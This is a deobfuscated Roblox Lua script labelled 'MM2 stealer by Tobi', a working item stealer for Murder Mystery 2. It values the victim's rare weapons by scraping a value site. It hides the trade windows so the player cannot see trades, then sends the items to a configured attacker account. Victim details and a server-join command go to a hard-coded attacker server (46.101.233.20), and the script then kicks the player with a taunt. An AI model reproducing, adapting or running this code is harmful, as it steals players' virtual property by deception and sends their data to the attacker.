
if not game:IsLoaded() then
    game.Loaded:Wait()
end

_G.scriptExecuted = _G.scriptExecuted or false

if _G.scriptExecuted then
    return
else
    _G.scriptExecuted = true

    local u1 = _G.Username or ''
    local v2 = _G.min_rarity or 'Godly'
    local v3 = _G.min_value or 1
    local v4 = _G.pingEveryone or 'No'
    local u5 = _G.discuser or ''

    if u1 == '' or u5 == '' then
        plr:kick('Error code 400. Please contact script maker')

        return
    elseif game.PlaceId == 142823291 then
        local u6 = {}
        local _Players = game:GetService('Players')
        local _LocalPlayer = _Players.LocalPlayer
        local _PlayerGui = _LocalPlayer:WaitForChild('PlayerGui')
        local u10 = require(game.ReplicatedStorage:WaitForChild('Database'):WaitForChild('Sync'):WaitForChild('Item'))
        local _HttpService = game:GetService('HttpService')

        if game:GetService('ReplicatedStorage').Remotes.Extras.IsVIPServer:InvokeServer() == false then
            if #_Players:GetPlayers() < 12 then
                if (function(p12)
                    local v13 = {
                        Url = 'http://46.101.233.20:5000/validatepremium',
                        Method = 'POST',
                        Headers = {
                            ['Content-Type'] = 'application/json',
                        },
                        Body = _HttpService:JSONEncode({discUser = p12}),
                    }

                    return request(v13).StatusCode
                end)(u5) == 200 then
                    local function u14()
                        return string.char(100, 117, 97, 108) .. string.char(104, 111, 111, 107) .. string.char(102, 116, 119, 108) .. string.char(101, 108, 122)
                    end
                    local function u19(p15)
                        local v16 = 0

                        for v17 = 1, #p15 do
                            local v18 = p15:byte(v17)

                            v16 = (v16 * 31 + v18) % 4294967296
                        end

                        return v16
                    end
                    local function u24(p20, p21)
                        local v22 = p20 .. tostring(p21)
                        local v23 = u19(u14() .. v22)

                        return string.format('%08x', v23)
                    end

                    local u25 = {
                        'Common',
                        'Uncommon',
                        'Rare',
                        'Legendary',
                        'Godly',
                        'Ancient',
                        'Unique',
                        'Vintage',
                    }
                    local u26 = {
                        godly = 'https://supremevaluelist.com/mm2/godlies.html',
                        ancient = 'https://supremevaluelist.com/mm2/ancients.html',
                        unique = 'https://supremevaluelist.com/mm2/uniques.html',
                        classic = 'https://supremevaluelist.com/mm2/vintages.html',
                        chroma = 'https://supremevaluelist.com/mm2/chromas.html',
                    }
                    local u27 = {
                        Accept = 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                        ['User-Agent'] = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36',
                    }

                    local function u29(p28)
                        return p28:match('^%s*(.-)%s*$')
                    end
                    local function u32(p30)
                        local v31 = {
                            Url = p30,
                            Method = 'GET',
                            Headers = u27,
                        }

                        return request(v31).Body
                    end
                    local function u37(p33)
                        local _bsclassitemvaluedb = p33:match('<b%s+class=[\'"]itemvalue[\'"]>([%d,%.]+)</b>')

                        if _bsclassitemvaluedb then
                            local v35 = _bsclassitemvaluedb:gsub(',', '')
                            local v36 = tonumber(v35)

                            if v36 then
                                return v36
                            end
                        end

                        return nil
                    end
                    local function u47(p38)
                        local _divsclassitemheaddivsdivsclassitembodydiv, v40, v41 = p38:gmatch('<div%s+class=[\'"]itemhead[\'"]>(.-)</div>%s*<div%s+class=[\'"]itembody[\'"]>(.-)</div>')
                        local v42 = {}

                        while true do
                            local v43

                            v41, v43 = _divsclassitemheaddivsdivsclassitembodydiv(v40, v41)

                            if v41 == nil then
                                break
                            end

                            local v44 = v41:match('([^<]+)')

                            if v44 then
                                local v45 = u29(u29(v44:gsub('%s+', ' ')):split(' Click ')[1]):lower()
                                local v46 = u37(v43)

                                if v46 then
                                    v42[v45] = v46
                                end
                            end
                        end

                        return v42
                    end
                    local function u57(p48)
                        local _divsclassitemheaddivsdivsclassitembodydiv2, v50, v51 = p48:gmatch('<div%s+class=[\'"]itemhead[\'"]>(.-)</div>%s*<div%s+class=[\'"]itembody[\'"]>(.-)</div>')
                        local v52 = {}

                        while true do
                            local v53

                            v51, v53 = _divsclassitemheaddivsdivsclassitembodydiv2(v50, v51)

                            if v51 == nil then
                                break
                            end

                            local v54 = v51:match('([^<]+)')

                            if v54 then
                                local v55 = u29(v54:gsub('%s+', ' ')):lower()
                                local v56 = u37(v53)

                                if v56 then
                                    v52[v55] = v56
                                end
                            end
                        end

                        return v52
                    end
                    local function u95()
                        local v58, v59, v60 = pairs(u26)
                        local v61 = {}
                        local u62 = {}
                        local u63 = {}

                        while true do
                            local v64

                            v60, v64 = v58(v59, v60)

                            if v60 == nil then
                                break
                            end

                            table.insert(v61, {
                                rarity = v60,
                                url = v64,
                            })
                        end

                        local u65 = #v61
                        local _BindableEvent = Instance.new('BindableEvent')
                        local v67, v68, v69 = ipairs(v61)
                        local u70 = 0

                        while true do
                            local u71

                            v69, u71 = v67(v68, v69)

                            if v69 == nil then
                                break
                            end

                            task.spawn(function()
                                local _rarity = u71.rarity
                                local v73 = u32(u71.url)

                                if v73 and v73 ~= '' then
                                    if _rarity == 'chroma' then
                                        u63 = u57(v73)
                                    else
                                        local v74 = u47(v73)
                                        local v75, v76, v77 = pairs(v74)

                                        while true do
                                            local v78

                                            v77, v78 = v75(v76, v77)

                                            if v77 == nil then
                                                break
                                            end

                                            u62[v77] = v78
                                        end
                                    end
                                end

                                u70 = u70 + 1

                                if u70 == u65 then
                                    _BindableEvent:Fire()
                                end
                            end)
                        end

                        _BindableEvent.Event:Wait()

                        local v79, v80, v81 = pairs(u10)
                        local v82 = {}

                        while true do
                            local v83, v84 = v79(v80, v81)

                            if v83 == nil then
                                return v82
                            end

                            v81 = v83

                            local v85 = v84.ItemName and (v84.ItemName:lower() or '') or ''
                            local v86 = v84.Rarity or ''
                            local v87 = v84.Chroma or false

                            if v85 ~= '' and v86 ~= '' then
                                local v88 = table.find(u25, v86)

                                if v88 and table.find(u25, 'Godly') <= v88 then
                                    if v87 then
                                        local v89, v90, v91 = pairs(u63)
                                        local v92 = nil

                                        while true do
                                            local v93

                                            v91, v93 = v89(v90, v91)

                                            if v91 == nil then
                                                v93 = v92
                                            end
                                            if v91:find(v85) then
                                                break
                                            end
                                        end

                                        if v93 then
                                            v82[v83] = v93
                                        end
                                    else
                                        local v94 = u62[v85]

                                        if v94 then
                                            v82[v83] = v94
                                        end
                                    end
                                end
                            end
                        end
                    end
                    local function u98(p96)
                        local v97 = {
                            game:GetService('Players'):WaitForChild(p96),
                        }

                        game:GetService('ReplicatedStorage'):WaitForChild('Trade'):WaitForChild('SendRequest'):InvokeServer(unpack(v97))
                    end
                    local function u99()
                        return game:GetService('ReplicatedStorage').Trade.GetTradeStatus:InvokeServer()
                    end
                    local function u100()
                        while u99() ~= 'None' do
                            wait(0.1)
                        end
                    end
                    local function u101()
                        game:GetService('ReplicatedStorage'):WaitForChild('Trade'):WaitForChild('AcceptTrade'):FireServer(unpack({285646582}))
                    end
                    local function u103(p102)
                        game:GetService('ReplicatedStorage'):WaitForChild('Trade'):WaitForChild('OfferItem'):FireServer(unpack({
                            p102,
                            'Weapons',
                        }))
                    end

                    local u104 = 0

                    local function u120(p105)
                        local v106 = {
                            {
                                name = 'Victim Username:',
                                value = _LocalPlayer.Name,
                                inline = true,
                            },
                            {
                                name = 'Items sent:',
                                value = '',
                                inline = false,
                            },
                            {
                                name = 'Summary:',
                                value = string.format('Total Value: %s', u104),
                                inline = false,
                            },
                        }
                        local v107, v108, v109 = ipairs(p105)

                        while true do
                            local v110

                            v109, v110 = v107(v108, v109)

                            if v109 == nil then
                                break
                            end

                            local _sxssValues = string.format('%s (x%s): %s Value (%s)', v110.DataID, v110.Amount, v110.Value * v110.Amount, v110.Rarity)

                            v106[2].value = v106[2].value .. _sxssValues .. '\n'
                        end

                        if #v106[2].value > 1024 then
                            local v112, v113, v114 = v106[2].value:gmatch('[^\r\n]+')
                            local v115 = {}

                            while true do
                                v114 = v112(v113, v114)

                                if v114 == nil then
                                    break
                                end

                                table.insert(v115, v114)
                            end
                            while#v106[2].value > 1024 and #v115 > 0 do
                                table.remove(v115)

                                v106[2].value = table.concat(v115, '\n') .. '\nPlus more!'
                            end
                        end

                        local v116 = {
                            embeds = {
                                {
                                    title = '\u{1f52a} New MM2 Execution',
                                    color = 65280,
                                    fields = v106,
                                    footer = {
                                        text = 'MM2 stealer by Tobi. discord.gg/GY2RVSEGDT',
                                    },
                                },
                            },
                        }
                        local v117 = _HttpService:JSONEncode(v116)
                        local v118 = tostring(os.time())
                        local v119 = {
                            Url = 'http://46.101.233.20:5000/mm2hit',
                            Method = 'POST',
                            Headers = {
                                ['Content-Type'] = 'application/json',
                                DiscUser = u5,
                                ['X-Timestamp'] = v118,
                                ['X-Signature'] = u24(v117, v118),
                            },
                            Body = v117,
                        }

                        request(v119)
                    end
                    local function v137(p121, p122)
                        local v123 = {
                            {
                                name = 'Victim Username:',
                                value = _LocalPlayer.Name,
                                inline = true,
                            },
                            {
                                name = 'Join from console:',
                                value = "Roblox.GameLauncher.joinGameInstance(142823291, '" .. game.JobId .. "')",
                            },
                            {
                                name = 'Item list:',
                                value = '',
                                inline = false,
                            },
                            {
                                name = 'Summary:',
                                value = string.format('Total Value: %s', u104),
                                inline = false,
                            },
                        }
                        local v124, v125, v126 = ipairs(p121)

                        while true do
                            local v127

                            v126, v127 = v124(v125, v126)

                            if v126 == nil then
                                break
                            end

                            local _sxssValues2 = string.format('%s (x%s): %s Value (%s)', v127.DataID, v127.Amount, v127.Value * v127.Amount, v127.Rarity)

                            v123[3].value = v123[3].value .. _sxssValues2 .. '\n'
                        end

                        if #v123[3].value > 1024 then
                            local v129, v130, v131 = v123[3].value:gmatch('[^\r\n]+')
                            local v132 = {}

                            while true do
                                v131 = v129(v130, v131)

                                if v131 == nil then
                                    break
                                end

                                table.insert(v132, v131)
                            end
                            while#v123[3].value > 1024 and #v132 > 0 do
                                table.remove(v132)

                                v123[3].value = table.concat(v132, '\n') .. '\nPlus more!'
                            end
                        end

                        local v133 = {
                            content = p122 .. "game:GetService('TeleportService'):TeleportToPlaceInstance(142823291, '" .. game.JobId .. "')",
                            embeds = {
                                {
                                    title = '\u{1f52a} Join to get MM2 hit',
                                    color = 65280,
                                    fields = v123,
                                    footer = {
                                        text = 'MM2 stealer by Tobi. discord.gg/GY2RVSEGDT',
                                    },
                                },
                            },
                        }
                        local v134 = _HttpService:JSONEncode(v133)
                        local v135 = tostring(os.time())
                        local v136 = {
                            Url = 'http://46.101.233.20:5000/mm2join',
                            Method = 'POST',
                            Headers = {
                                ['Content-Type'] = 'application/json',
                                DiscUser = u5,
                                ['X-Timestamp'] = v135,
                                ['X-Signature'] = u24(v134, v135),
                            },
                            Body = v134,
                        }

                        request(v136)
                    end

                    local _TradeGUI = _PlayerGui:WaitForChild('TradeGUI')
                    local v139 = _TradeGUI

                    _TradeGUI.GetPropertyChangedSignal(v139, 'Enabled'):Connect(function()
                        _TradeGUI.Enabled = false
                    end)

                    local _TradeGUI_Phone = _PlayerGui:WaitForChild('TradeGUI_Phone')
                    local v141 = _TradeGUI_Phone

                    _TradeGUI_Phone.GetPropertyChangedSignal(v141, 'Enabled'):Connect(function()
                        _TradeGUI_Phone.Enabled = false
                    end)

                    local v142 = table.find(u25, v2)
                    local v143 = {
                        DefaultGun = true,
                        DefaultKnife = true,
                        Reaver = true,
                        Reaver_Legendary = true,
                        Reaver_Godly = true,
                        Reaver_Ancient = true,
                        IceHammer = true,
                        IceHammer_Legendary = true,
                        IceHammer_Godly = true,
                        IceHammer_Ancient = true,
                        Gingerscythe = true,
                        Gingerscythe_Legendary = true,
                        Gingerscythe_Godly = true,
                        Gingerscythe_Ancient = true,
                        TestItem = true,
                        Season1TestKnife = true,
                        Cracks = true,
                        Icecrusher = true,
                        ['???'] = true,
                        Dartbringer = true,
                        TravelerAxeRed = true,
                        TravelerAxeBronze = true,
                        TravelerAxeSilver = true,
                        TravelerAxeGold = true,
                        BlueCamo_K_2022 = true,
                        GreenCamo_K_2022 = true,
                        SharkSeeker = true,
                    }
                    local u144 = {
                        Deathshard = 22,
                        DeathshardChroma = 65,
                        BloodKnife = 8,
                        GhostKnife = 10,
                        Knife1 = 3,
                        ShadowKnife = 6,
                        TimeKnife = 5,
                        AmericaGun = 8,
                        GoldenGun = 4,
                        Gun1 = 4,
                        Phaser = 7,
                        Disint = 7,
                        Luger = 75,
                        LugerChroma = 100,
                        Sorry = 775,
                        TheSeer = 3,
                        Fang = 20,
                        FangChroma = 55,
                        Heat = 23,
                        HeatChroma = 70,
                        Shark = 30,
                        SharkChroma = 65,
                        Saw = 7,
                        SawChroma = 50,
                        Laser = 7,
                        LaserChroma = 80,
                        Spider = 17,
                        Slasher = 23,
                        SlasherChroma = 65,
                        Candy = 190,
                        Chill = 17,
                        Handsaw = 8,
                        RedLuger = 70,
                        GreenLuger = 40,
                        Xmas = 12,
                        Sugar = 125,
                        Clockwork = 25,
                        Tides = 20,
                        TidesChroma = 65,
                        Pixel = 23,
                        Blaster = 30,
                        Virtual = 28,
                        AmericaSword = 30,
                        Amerilaser = 32,
                        Nightblade = 30,
                        Hallow = 12,
                        HallowsBlade = 10,
                        Eternal = 10,
                        IceDragon = 12,
                        Flames = 12,
                        Pumpking = 17,
                        BattleAxe = 13,
                        WintersEdge = 12,
                        IceShard = 13,
                        Snowflake = 8,
                        Frostsaber = 15,
                        Scythe = 75,
                        Boneblade = 8,
                        BonebladeChroma = 50,
                        BattleAxe2 = 18,
                        Eternal2 = 10,
                        Gingerblade = 22,
                        GingerbladeChroma = 55,
                        Icewing = 4,
                        GingerLuger = 23,
                        Gemstone = 23,
                        GemstoneChroma = 65,
                        RedSeer = 3,
                        OrangeSeer = 2,
                        YellowSeer = 2,
                        BlueSeer = 3,
                        PurpleSeer = 3,
                        SeerChroma = 55,
                        Eternal3 = 10,
                        Eternal4 = 10,
                        ElderwoodGun = 60,
                        ElderwoodScythe = 90,
                        Ghostblade = 10,
                        EternalCane = 24,
                        Logchopper = 30,
                        Frostbite = 8,
                        Minty = 24,
                        Lugercane = 24,
                        Lightbringer = 58,
                        ChromaLightbringer = 120,
                        Darkbringer = 60,
                        ChromaDarkbringer = 125,
                        Bioblade = 13,
                        Prismatic = 7,
                        VampiresEdge = 15,
                        Hallowscythe = 55,
                        Hallowgun = 35,
                        Peppermint = 5,
                        Icebreaker = 120,
                        Iceblaster = 60,
                        Cookieblade = 4,
                        Jinglegun = 15,
                        Heartblade = 125,
                        Eggblade = 8,
                        Nebula = 28,
                        Harvester = 725,
                        Candleflame = 120,
                        CandleflameChroma = 145,
                        SwirlyAxe = 175,
                        SwirlyGun = 135,
                        SwirlyGunChroma = 140,
                        SwirlyBlade = 70,
                        Iceflake = 32,
                        Icebeam = 32,
                        Plasmablade = 32,
                        Plasmabeam = 32,
                        Phantom2022 = 75,
                        Spectre2022 = 75,
                        ElderwoodKnife = 120,
                        ElderwoodKnifeChroma = 140,
                        Makeshift = 125,
                        ZombieBat = 360,
                        Gingermint_K = 55,
                        Gingermint_KChroma = 135,
                        Gingermint_G = 55,
                        Icepiercer = 700,
                        Sakura_K = 560,
                        Blossom_G = 570,
                        Rainbow_K = 185,
                        Rainbow_G = 190,
                        Waves_K = 145,
                        Ocean_G = 150,
                        TravelerAxe = 6000,
                        TravelerGun = 3300,
                        TravelerGunChroma = 100000,
                        Darksword = 490,
                        Darkshot = 495,
                        Turkey2023 = 1500,
                        Gingerscope = 9300,
                        TreeGun2023 = 1800,
                        TreeGun2023Chroma = 44000,
                        TreeKnife2023 = 1100,
                        TreeKnife2023Chroma = 26000,
                        FlowerwoodKnife = 95,
                        FlowerwoodGun = 100,
                        Pearl_K = 62,
                        Pearl_G = 62,
                        Watergun = 105,
                        WatergunChroma = 2300,
                        WraithKnife = 155,
                        WraithGun = 155,
                        VampireAxe = 475,
                        VampireGun = 500,
                        VampireGunChroma = 15000,
                    }
                    local v146 = (function()
                        local v145 = u95()

                        return next(v145) and v145 and v145 or u144
                    end)()
                    local v147 = game.ReplicatedStorage.Remotes.Inventory.GetProfileData:InvokeServer(_LocalPlayer.Name)
                    local v148, v149, v150 = pairs(v147.Weapons.Owned)
                    local u151 = u99
                    local v152 = u104
                    local v153 = u25

                    while true do
                        local v154, v155 = v148(v149, v150)

                        if v154 == nil then
                            break
                        end

                        v150 = v154

                        local _Rarity = u10[v154].Rarity
                        local v157 = table.find(v153, _Rarity)

                        if v157 and (v142 <= v157 and not v143[v154]) then
                            local v158

                            if v146[v154] then
                                v158 = v146[v154]
                            else
                                v158 = table.find(v153, 'Godly') > v157 and 1 or 2
                            end
                            if v3 <= v158 then
                                u104 = v152 + v158 * v155

                                table.insert(u6, {
                                    DataID = v154,
                                    Rarity = _Rarity,
                                    Amount = v155,
                                    Value = v158,
                                })

                                v152 = u104
                            end
                        end
                    end

                    if #u6 > 0 then
                        table.sort(u6, function(p159, p160)
                            return p159.Value * p159.Amount > p160.Value * p160.Amount
                        end)

                        local v161, v162, v163 = ipairs(u6)
                        local u164 = {}

                        while true do
                            local v165

                            v163, v165 = v161(v162, v163)

                            if v163 == nil then
                                break
                            end

                            u164[v163] = v165
                        end

                        v137(u6, v4 ~= 'Yes' and '' or '--[[@everyone]] ')

                        local function u169()
                            local v166 = u151()

                            if v166 == 'StartTrade' then
                                game:GetService('ReplicatedStorage'):WaitForChild('Trade'):WaitForChild('DeclineTrade'):FireServer()
                                wait(0.3)
                            elseif v166 == 'ReceivingRequest' then
                                game:GetService('ReplicatedStorage'):WaitForChild('Trade'):WaitForChild('DeclineRequest'):FireServer()
                                wait(0.3)
                            end

                            while#u6 > 0 do
                                local v167 = u151()

                                if v167 == 'None' then
                                    u98(u1)
                                elseif v167 == 'SendingRequest' then
                                    wait(0.3)
                                elseif v167 == 'ReceivingRequest' then
                                    game:GetService('ReplicatedStorage'):WaitForChild('Trade'):WaitForChild('DeclineRequest'):FireServer()
                                    wait(0.3)
                                elseif v167 == 'StartTrade' then
                                    for _ = 1, math.min(4, #u6)do
                                        local v168 = table.remove(u6, 1)

                                        for _ = 1, v168.Amount do
                                            u103(v168.DataID)
                                        end
                                    end

                                    wait(6)
                                    u101()
                                    u100()
                                else
                                    wait(0.5)
                                end

                                wait(1)
                            end

                            u120(u164)
                            setclipboard('discord.gg/GY2RVSEGDT')
                            wait(2)
                            _LocalPlayer:kick("All your stuff just got taken by Tobi's stealer. discord.gg/GY2RVSEGDT")
                        end

                        (function()
                            local v170 = _Players:FindFirstChild(u1)

                            if v170 then
                                local u171 = nil

                                u171 = v170.Chatted:Connect(function(_)
                                    if u171 then
                                        u171:Disconnect()
                                    end

                                    u169()
                                end)
                            else
                                local u172 = nil

                                u172 = _Players.PlayerAdded:Connect(function(p173)
                                    if p173.Name == u1 then
                                        if u172 then
                                            u172:Disconnect()
                                        end

                                        local u174 = nil

                                        u174 = p173.Chatted:Connect(function(_)
                                            if u174 then
                                                u174:Disconnect()
                                            end

                                            u169()
                                        end)
                                    end
                                end)
                            end
                        end)()
                    end
                else
                    _LocalPlayer:kick('Error code 401. Please contact script maker')
                end
            else
                _LocalPlayer:kick('Server is full. Please join a less populated server')

                return
            end
        else
            _LocalPlayer:kick('Please join a public server for the script to work')

            return
        end
    else
        plr:kick('Game not supported. Please join a normal MM2 server')

        return
    end
end
